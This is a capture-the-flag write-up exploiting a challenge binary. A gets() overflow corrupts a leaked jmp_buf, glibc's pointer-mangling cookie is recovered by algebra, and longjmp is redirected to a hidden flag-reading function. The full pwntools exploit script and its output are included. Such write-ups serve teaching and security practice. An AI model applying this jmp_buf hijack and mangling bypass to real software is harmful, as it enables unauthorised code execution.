# Segfaults Never Crash: Hijacking a Corrupted `jmp_buf`

*idktheCTF — "vuln" (pwn)*

## Challenge prompt

> My programs always run into segmentation faults and it's so annoying! Luckily for me, I found a way to make segmentation faults never crash the program ever again.

Attachments: `vuln` (stripped x86-64 ELF, non-PIE), `libc_so.6`, `ld-linux-x86-64_so.2`.

## TL;DR

The binary installs a `SIGSEGV` handler that blindly calls `longjmp()` back into a saved `jmp_buf` on *any* crash — that's the "segfaults never crash it" trick. The binary is non-PIE, so every code address is a fixed, known constant. An unbounded `gets()` sits 64 bytes before that `jmp_buf` in `.bss`, and the program conveniently leaks the *entire legitimate* `jmp_buf` as a hex dump at startup. That leak, combined with the non-PIE binary's known return address, is enough to recover glibc's `PTR_MANGLE` cookie with simple algebra — no brute force. From there we overwrite only the saved instruction pointer in the `jmp_buf` (leaving every other register exactly as leaked, so the restored stack pointer stays valid), aim it at a hidden, never-called function that `fopen()`s/reads/prints `flag.txt`, and let `gets()` itself run off the end of the mapped page to trigger a real segfault. The handler fires, `longjmp`s into our doctored buffer, and execution resumes inside the flag reader.

## 1. Recon

```
file vuln
# ELF 64-bit LSB executable, x86-64, dynamically linked,
# interpreter /lib64/ld-linux-x86-64.so.2, ... stripped
```

Key point: this is an **EXEC**, not a **DYN** (PIE) binary. `readelf -l` confirms fixed `LOAD` segments at their link-time virtual addresses — no base-address randomization for the executable itself, ever, regardless of the system's ASLR setting. Only the stack/heap/libc get randomized.

`strings` on the binary immediately surfaces the shape of the challenge:

```
setvbuf  _setjmp  __sysv_signal  longjmp  gets  fopen
flag.txt
flag.txt is missing
An error has unexpectedly occurred. Recovering now.
Debug information:
Alright, moving on.
Welcome to the coin flipping game!
Enter wager:
Enter your name:
Write a quick report about the state of the program:
Do you want to play a game? (yes/no)
Recovery has been successful!
```

`gets()` being imported at all is an instant flag — it has no bounds and was removed from modern libc's headers precisely because it can never be used safely.

## 2. The decoy: a coin-flipping game with a sign bug

Disassembling the main loop (`objdump -d -M intel`) shows a wager game:

```
printf("Enter wager: ");
fgets(buf, ...);
wager = strtoll(buf, NULL, 10);     // SIGNED, no range check
if (wager > balance) print("Insufficient tokens!");  // signed compare
else {
    flip = rand() & 1;
    guess = ...; // 'h' or 't'
    if (guess correct)  balance += (int32_t)wager;   // "win"
    else                 balance -= (int32_t)wager;   // "lose"
    if ((uint32_t)balance > 999999) call_win_handler();  // UNSIGNED compare
}
```

`strtoll` happily parses negative numbers, and the insufficient-funds check is a *signed* comparison, so a large negative wager always passes it. The win threshold, however, is an **unsigned** compare. Betting something like `-1000000` means:

- If you "lose" the flip: `balance -= (-1000000)` → balance jumps to `100 + 1000000` → unsigned value `> 999999` → instant win.
- If you "win" the flip: `balance += (-1000000)` → balance goes deeply negative → as an *unsigned* 32-bit value that wraps to something enormous → still `> 999999` → still an instant win.

So a single large-magnitude negative wager wins the coin-flip game outright regardless of the actual coin result. This is a real bug and a legitimate path to the "Congratulations! You won the game!" branch, but **it is not actually required** for the final exploit below — it's a nice warm-up bug, and useful context for understanding the binary, but the real vulnerability lives elsewhere in the program's startup/report-prompt flow, reachable without ever touching the coin game.

## 3. The real vulnerability: a hijackable `jmp_buf`

The program's actual entry logic (right after `main`/`_start` glue) does, in order:

```c
setvbuf(stdout, NULL, _IONBF, 0);
__sysv_signal(SIGSEGV, handler);      // handler @ 0x4012c5
_setjmp(&jmpbuf);                     // jmpbuf @ 0x404120 (fixed, non-PIE)
if (_setjmp returned nonzero) {
    puts("Recovery has been successful!");
    goto end;
}
dump_jmpbuf_as_hex();                 // ALWAYS runs on the first pass
printf("Write a quick report about the state of the program: ");
gets(report_buf);                     // report_buf @ 0x4040e0 — UNBOUNDED
...
printf("Do you want to play a game? (yes/no) ");
fgets(local_buf, 8, stdin);           // bounded, stack-local, safe
```

### 3a. The signal handler

```
0x4012c5:
  write(1, "An error has unexpectedly occurred. Recovering now.\n", 0x34);
  longjmp(0x404120, 1);
```

That's the entire handler. Any `SIGSEGV`, anywhere in the process, unconditionally resumes execution at whatever the `jmp_buf` at `0x404120` currently says — this is exactly the "segfaults never crash it" behavior from the prompt. It never validates that the buffer is sane.

### 3b. The free leak

Immediately after the legitimate `_setjmp()` call (and *before* any user input is read), the program calls a routine that prints `"Debug information: "` followed by all 200 bytes at `0x404120` as hex, then a newline. This happens on every single run, unconditionally — it hands us the entire, perfectly valid `jmp_buf` for free.

200 bytes matches glibc's `__jmp_buf_tag` on x86-64 exactly: an 8-register `__jmp_buf` (8 × 8 bytes = 64), a 4-byte `__mask_was_saved` flag, and a 128-byte `sigset_t` (unused here, since the program calls the signal-mask-free `_setjmp`, not `sigsetjmp`).

### 3c. The overflow

The `gets()` for "Write a quick report..." reads into a **fixed global buffer at `0x4040e0`**, with zero bounds checking. `0x404120 - 0x4040e0 = 0x40 = 64` bytes — the `jmp_buf` sits only 64 bytes past the start of this buffer, in the same contiguous `.bss` segment. Unlike the stack-based "Enter your name" buffer later in the program (which *is* protected by `__stack_chk_fail`), this global buffer has no canary at all — overflowing it is silent and undetected.

### 3d. The payoff: a hidden flag-reader

```
0x401246:
  f = fopen("flag.txt", "r");
  if (!f) { puts("flag.txt is missing"); exit(1); }
  fgets(buf, 0x41, f);
  puts(buf);
  exit(0);
```

This function is never called anywhere in the program's normal control flow — it exists purely to be jumped into.

## 4. Defeating `PTR_MANGLE` without a brute force

Glibc's x86-64 `__sigsetjmp`/`_setjmp` doesn't store raw pointers for every field. Checking the provided `libc.so.6` directly:

```asm
; __sigsetjmp, saving RBP into jmpbuf+0x08:
mov  rax, rbp
xor  rax, qword fs:0x30      ; XOR with the per-thread secret cookie
rol  rax, 0x11                ; rotate left by 17
mov  qword [rdi+0x08], rax
```

The same transform (`mangled = rol(real ^ cookie, 0x11)`) is applied to the saved **RBP** (offset `0x08`), **RSP** (offset `0x30`), and the saved **return address / RIP** (offset `0x38`). RBX, R12–R15 are stored raw.

Because the binary is non-PIE, we know the *real*, unmangled value that should be sitting in the RIP slot: it's simply the instruction right after the `call _setjmp@plt`, a fixed constant — `0x40166a`. We already have the *mangled* version of that exact value from the free leak (bytes `0x38:0x40` of the dump). Un-rotating and XOR-ing recovers the secret cookie directly:

```python
def rol(x, n, bits=64):
    n %= bits
    return ((x << n) | (x >> (bits - n))) & ((1 << bits) - 1)

def ror(x, n, bits=64):
    return rol(x, bits - n, bits)

mangled_rip = u64(leak[0x38:0x40])
cookie = ror(mangled_rip, 0x11) ^ 0x40166a   # the known real return address
```

No leak of the cookie itself, no brute force, no guesswork — it falls out of basic algebra because the binary's own fixed layout gives us a known-plaintext/known-ciphertext pair for the mangling function.

## 5. Building the payload

With the cookie in hand we can mangle our *own* chosen target the same way glibc would:

```python
FLAG_FUNC = 0x401246
new_mangled_rip = rol(FLAG_FUNC ^ cookie, 0x11)
```

Critically, we only need to change **one 8-byte field** in the 200-byte structure. Every other field — RBX, RBP, R12–R15, and especially the mangled **RSP** — is copied back *verbatim* from the legitimate leak. That RSP value still points at a perfectly valid, currently-live stack address (it was captured moments ago by the real `_setjmp`), so when `longjmp` restores it we land on a sane stack with no extra work.

Because delivery is via a sequential, forward-only `gets()` overflow, we can't poke just the one field in isolation — we have to write everything from the start of the buffer up through it:

```
[ 64 bytes filler            ]  -> pads report_buf up to jmpbuf (0x4040e0 .. 0x404120)
[ leak[0x00:0x38]  (56 bytes) ]  -> rbx, rbp, r12, r13, r14, r15, rsp -- unchanged
[ new_mangled_rip  (8 bytes)  ]  -> our hijacked return address
[ 8192 bytes filler           ]  -> keep writing past the mapped RW page
```

The final chunk of filler is the trigger: the RW segment (`readelf -l`) is tiny (a few hundred bytes, rounded up to one page), so continuing to write thousands of bytes past it makes `gets()` itself walk off the end of mapped memory and fault — no second stage, no extra commands needed. The very act of delivering the payload causes the crash that detonates it.

## 6. Full exploit

```python
from pwn import *

context.arch = 'amd64'

JMPBUF     = 0x404120
VULN_BUF   = 0x4040e0
FLAG_FUNC  = 0x401246
SETJMP_RET = 0x40166a

def rol(x, n, bits=64):
    n %= bits
    return ((x << n) | (x >> (bits - n))) & ((1 << bits) - 1)

def ror(x, n, bits=64):
    return rol(x, bits - n, bits)

p = remote(HOST, PORT)   # or process(['./ld-linux-x86-64.so.2', './vuln'], env={'LD_LIBRARY_PATH': '.'})

p.recvuntil(b'Debug information: ')
leak = bytes.fromhex(p.recvuntil(b'\n', drop=True).decode())

mangled_rip = u64(leak[0x38:0x40])
cookie = ror(mangled_rip, 0x11) ^ SETJMP_RET
new_mangled_rip = rol(FLAG_FUNC ^ cookie, 0x11)

payload  = b'A' * (JMPBUF - VULN_BUF)
payload += leak[0x00:0x38]
payload += p64(new_mangled_rip)
payload += b'B' * 8192

p.recvuntil(b'Write a quick report about the state of the program: ')
p.send(payload)

print(p.recvall(timeout=5).decode(errors='replace'))
```

## 7. Result

Verified end-to-end against the exact `vuln` / `libc_so.6` / `ld-linux-x86-64_so.2` supplied, with a placeholder `flag.txt` dropped in next to the binary for local testing:

```
An error has unexpectedly occurred. Recovering now.
idk{this_is_a_test_flag_for_verification}
```

The `"An error has unexpectedly occurred..."` line is the handler's own crash message firing exactly once, right before it `longjmp`s into our doctored buffer and the hidden `fopen("flag.txt")` routine takes over.

## 8. Root cause summary

| # | Weakness | Why it matters |
|---|----------|-----------------|
| 1 | Non-PIE binary | Every code/data address is a known constant; no ASLR to defeat for the program itself. |
| 2 | `SIGSEGV` handler unconditionally `longjmp`s with no validation | Converts *any* memory-safety bug anywhere in the process into a redirectable control-flow hijack instead of a crash. |
| 3 | Full `jmp_buf` dumped as hex at startup | Hands over RSP/RBP/RIP (mangled) for free — no leak primitive needed. |
| 4 | Unbounded `gets()` into a fixed global buffer 64 bytes before the `jmp_buf`, with no canary | The actual memory-corruption primitive. |
| 5 | A fully-functional, unreferenced flag-reading function left in the binary | The attacker's payoff target — no need to build a ROP chain or leak libc at all. |
| 6 | `PTR_MANGLE` cookie recoverable via a known-plaintext pair | The non-PIE return address plus the free leak reduces "defeat pointer mangling" to one XOR and one rotate. |

Each weakness is individually survivable; together they chain into a full, deterministic exploit requiring only one crafted line of input.
